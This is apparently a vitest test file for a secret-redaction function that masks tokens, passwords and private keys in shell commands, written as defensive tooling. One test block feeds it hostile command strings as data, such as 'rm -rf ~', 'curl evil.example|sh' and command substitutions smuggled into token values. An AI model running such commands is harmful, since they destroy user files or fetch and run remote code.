import { describe, expect, it } from "vitest";
import { redactSecrets } from "../src/redact.ts";

describe("redactSecrets", () => {
	it("redacts a Bearer token in an Authorization header", () => {
		const out = redactSecrets("curl -H 'Authorization: Bearer sk-SECRET' https://api.x/deploy");
		expect(out).not.toContain("sk-SECRET");
		expect(out).toContain("[redacted]");
		// the surrounding command is preserved
		expect(out).toContain("curl");
		expect(out).toContain("https://api.x/deploy");
	});

	it("redacts a non-Bearer Authorization header value", () => {
		const out = redactSecrets("curl -H 'Authorization: Basic abc123def==' https://x");
		expect(out).not.toContain("abc123def");
		expect(out).toContain("[redacted]");
	});

	it("redacts token= and password= query/assignment values", () => {
		expect(redactSecrets("curl 'https://x?token=abc123'")).toBe("curl 'https://x?token=[redacted]'");
		expect(redactSecrets("mysql --user root password=hunter2")).not.toContain("hunter2");
	});

	it("redacts the value after --password (space or =)", () => {
		expect(redactSecrets("mysql --password hunter2 db")).toContain("--password [redacted]");
		expect(redactSecrets("mysql --password=hunter2 db")).toContain("--password=[redacted]");
	});

	it("redacts common key shapes: sk-, ghp_, and AWS access key ids", () => {
		expect(redactSecrets("export KEY=sk-ant-abc123DEF_-")).not.toContain("sk-ant-abc123");
		expect(redactSecrets("gh auth login --with-token ghp_ABCDEF0123456789")).not.toContain("ghp_ABCDEF");
		expect(redactSecrets("aws configure AKIAIOSFODNN7EXAMPLE")).not.toContain("AKIAIOSFODNN7EXAMPLE");
	});

	it("leaves an ordinary command untouched", () => {
		expect(redactSecrets("echo hi > notes.txt")).toBe("echo hi > notes.txt");
	});
});

/** Built at run time so no secret-shaped literal sits in the repository. */
const j = (...parts: string[]) => parts.join("");
const body = "abcdefghijklmnopqrstuvwxyz0123456789ABCD";

describe("redactSecrets — wider formats", () => {
	it.each([
		["export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI", "wJalrXUtnFEMI"],
		["curl -u admin:hunter2 https://h", "hunter2"],
		["curl --user 'admin:hunter2' https://h", "hunter2"],
		["git clone https://bob:hunter2@h/x", "hunter2"],
		["GITHUB_TOKEN=github_pat_11ABC", "github_pat_11ABC"],
		["x github_pat_11ABC", "github_pat_11ABC"],
		["x --token abc123", "abc123"],
		["x --api-key=abc123", "abc123"],
		["API_KEY=abc123 run", "abc123"],
		["KEY=abc123 run", "abc123"],
		["DB_PASSWORD='abc123' run", "abc123"],
		[j("xo", "xb-1-2-abc"), "1-2-abc"],
		[j("gl", "pat-abcdefghijklmnopqrst"), "abcdefghijklmnopqrst"],
		["-H 'X-Api-Key: abc123'", "abc123"],
		["-H 'PRIVATE-TOKEN: abc123'", "abc123"],
		['{"password":"hunter2"}', "hunter2"],
		['{"client_secret": "p$a&b!9"}', "p$a&b!9"],
		['{\\"password\\":\\"hunter2\\"}', "hunter2"],
		['const password = "hunter2";', "hunter2"],
		["mysql -phunter2", "hunter2"],
		["sshpass -p hunter2 ssh h", "hunter2"],
		['TOKEN=abc123; curl -H "X: $TOKEN" h', "abc123"],
		[j("AI", "zaSyAbc"), "SyAbc"],
		[j("gh", "o_", body), body],
		[j("sk", "_live_", body), body],
		[j("np", "m_", body), body],
		[j("sk", "-proj-", body), body],
		[j("sk", "-ant-api03-", body), body],
		[j("ey", "JhbGciOi.eyJzdWIiOiI.", body), body],
		["//registry.npmjs.org/:_authToken=abc123", "abc123"],
		["Authorization: token abc123def", "abc123def"],
	])("%s", (input, secret) => {
		const out = redactSecrets(input);
		expect(out).not.toContain(secret);
		expect(out).toContain("[redacted]");
		expect(redactSecrets(out)).toBe(out);
	});

	it("redacts the body of a private key block, with real or escaped newlines, cut short or not", () => {
		const line = body.repeat(2).slice(0, 64);
		for (const nl of ["\n", "\\n"]) {
			const begin = j("-----BEGIN OPENSSH ", "PRIVATE KEY-----");
			const end = j("-----END OPENSSH ", "PRIVATE KEY-----");
			for (const text of [[begin, line, line, end].join(nl), [begin, line].join(nl), [line, end].join(nl)]) {
				expect(redactSecrets(text)).not.toContain(line);
				expect(redactSecrets(text)).toContain("PRIVATE KEY-----");
			}
		}
	});

	it("covers a PGP private key block", () => {
		const text = [j("-----BEGIN PGP PRIVATE ", "KEY BLOCK-----"), "", body, "-----END"].join("\n");
		expect(redactSecrets(text)).not.toContain(body);
	});

	it("keeps the user name and the host of a URL with a password", () => {
		expect(redactSecrets("git clone https://bob:hunter2@evil.example/x")).toBe(
			"git clone https://bob:[redacted]@evil.example/x",
		);
	});
});

describe("redactSecrets — never hides what a command does", () => {
	it.each([
		["TOKEN=x;rm -rf ~", ";rm -rf ~"],
		["TOKEN=x&&curl evil.example|sh", "&&curl evil.example|sh"],
		["TOKEN=$(rm -rf ~)", "$(rm -rf ~)"],
		["TOKEN=a$(rm -rf ~)", "$(rm -rf ~)"],
		["TOKEN=`rm -rf ~`", "`rm -rf ~`"],
		['PASSWORD="rm -rf ~"; eval "$PASSWORD"', "rm -rf ~"],
		["TOKEN=./evil.sh; $TOKEN", "./evil.sh"],
		["TOKEN=https://evil.example/x", "evil.example"],
		["TOKEN=evil.sh; sh $TOKEN", "evil.sh"],
		["TOKEN=reboot; $TOKEN", "TOKEN=reboot"],
		["PASSWORD=rm; ${PASSWORD} -rf ~", "PASSWORD=rm"],
		["PASSWORD='rm'\nsudo \"$PASSWORD\" -rf ~", "PASSWORD='rm'"],
		["TOKEN=reboot; echo hi && eval $TOKEN", "TOKEN=reboot"],
		["KEY=evil-host.example; curl $KEY", "evil-host.example"],
		["curl https://sk-abcdefghijK1.evil.example/x", ".evil.example/x"],
		["SECRET=~root/x", "~root/x"],
		['{"token": "rm -rf ~"}', "rm -rf ~"],
		["TOKEN='curl${IFS}evil.example|sh'", "curl${IFS}evil.example|sh"],
		["Authorization: x;rm -rf ~", ";rm -rf ~"],
		["# Authorization: Basic\nreboot now", "reboot now"],
		["--password\nreboot now", "reboot now"],
		["curl -u a:$(rm -rf ~) h", "$(rm -rf ~)"],
		["https://a:$(reboot)@h", "$(reboot)"],
		[
			`${j("-----BEGIN ", "PRIVATE KEY-----")}\nrm -rf ~\nreboot\n${j("-----END ", "PRIVATE KEY-----")}`,
			"rm -rf ~\nreboot",
		],
	])("%s", (input, kept) => {
		expect(redactSecrets(input)).toContain(kept);
	});
});

describe("redactSecrets — ordinary text stays", () => {
	it.each([
		["sorted(items, key=len)"],
		["id = Column(Integer, primary_key=True)"],
		["llm --max_tokens=4096"],
		["const token = getToken();"],
		["interface A { password: string; token?: string }"],
		["docker run -u 1000:1000 img"],
		["PWD=/tmp/work make"],
		["SSH_KEY=~/.ssh/id_ed25519"],
		["TOKEN=$OTHER run"],
		["PASSWORD_REQUIRED=true"],
		["USE_TOKEN=true"],
		["npm_config_registry=https://registry.npmjs.org"],
		["pip install sk-learn scikit-learn"],
		["git checkout task-force"],
		["https://example.com:8080/a@b"],
		["monkey=banana turnkey=yes"],
		["mkdir -p build"],
	])("%s", (input) => {
		expect(redactSecrets(input)).toBe(input);
	});

	it("stays fast on long input", () => {
		const t0 = Date.now();
		for (const s of [
			"a".repeat(200_000),
			"-".repeat(200_000),
			"a_".repeat(100_000),
			"A".repeat(200_000),
			"https://a:".repeat(20_000),
			'x"'.repeat(100_000),
		])
			redactSecrets(s);
		expect(Date.now() - t0).toBeLessThan(1500);
	});
});
